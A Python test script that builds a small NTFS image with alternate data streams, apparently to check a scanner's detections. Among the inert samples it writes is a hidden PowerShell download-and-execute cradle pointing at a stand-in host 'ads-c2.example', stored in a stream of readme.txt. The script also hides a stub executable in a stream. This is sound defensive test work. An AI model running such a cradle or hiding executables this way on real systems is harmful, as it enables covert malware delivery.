#!/usr/bin/env python3
"""Build a small NTFS test image with alternate data streams (ADS) - no root needed.

Uses mkntfs + ntfscp (ntfs-3g package) on a plain file. All payloads are inert
(a PE header stub that does nothing, text that is never executed, .example domains).

    python3 tests/make_test_ntfs.py OUT.dd

Streams created:
  invoice.txt:payload.exe   PE executable hidden in a stream             -> HIGH
  readme.txt:cfg            PowerShell download cradle (text, no ext)     -> script findings + URL
  setup.txt:Zone.Identifier Mark-of-the-Web, ZoneId=3 + HostUrl           -> provenance + URL
  photo.txt:SmartScreen     benign Windows stream                         -> INFO only
"""
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path


def tool(name):
    for d in ("", "/usr/sbin/", "/sbin/"):
        p = shutil.which(name) if not d else (d + name if Path(d + name).exists() else None)
        if p:
            return p
    sys.exit(f"{name} not found (apt install ntfs-3g)")


def fake_pe():
    b = bytearray(512)
    b[0:2] = b"MZ"
    b[0x3C:0x40] = (0x80).to_bytes(4, "little")
    b[0x4E:0x4E + 38] = b"This program cannot be run in DOS mode"
    b[0x80:0x84] = b"PE\x00\x00"
    b[0x84:0x86] = (0x14C).to_bytes(2, "little")      # i386; no sections -> inert
    return bytes(b)


def main(out):
    out = Path(out)
    out.parent.mkdir(parents=True, exist_ok=True)
    mkntfs, ntfscp = tool("mkntfs"), tool("ntfscp")
    with open(out, "wb") as f:
        f.truncate(16 << 20)
    subprocess.run([mkntfs, "-F", "-Q", "-q", "-L", "TESTNTFS", "-s", "512", str(out)], check=True,
                   capture_output=True)
    hosts = {
        "invoice.txt": b"Invoice 2026-001: total 0.00\r\n",
        "readme.txt": b"Nothing to see here.\r\n",
        "setup.txt": b"pretend installer\r\n",
        "photo.txt": b"pretend photo\r\n",
    }
    streams = [
        ("invoice.txt", "payload.exe", fake_pe()),
        ("readme.txt", "cfg",
         b"powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString("
         b"'https://ads-c2.example/stage.ps1')\"\r\n"),
        ("setup.txt", "Zone.Identifier",
         b"[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://ads-referrer.example/page\r\n"
         b"HostUrl=https://dl.ads-zone.example/setup.exe\r\n"),
        ("photo.txt", "SmartScreen", b"Anaheim"),
    ]
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        for name, data in hosts.items():
            (td / name).write_bytes(data)
            subprocess.run([ntfscp, "-f", "-q", str(out), str(td / name), "/" + name], check=True)
        for i, (host, stream, data) in enumerate(streams):
            src = td / f"s{i}"
            src.write_bytes(data)
            subprocess.run([ntfscp, "-f", "-q", "-N", stream, str(out), str(src), "/" + host], check=True)
    print(out)


if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "ntfs_ads.dd")
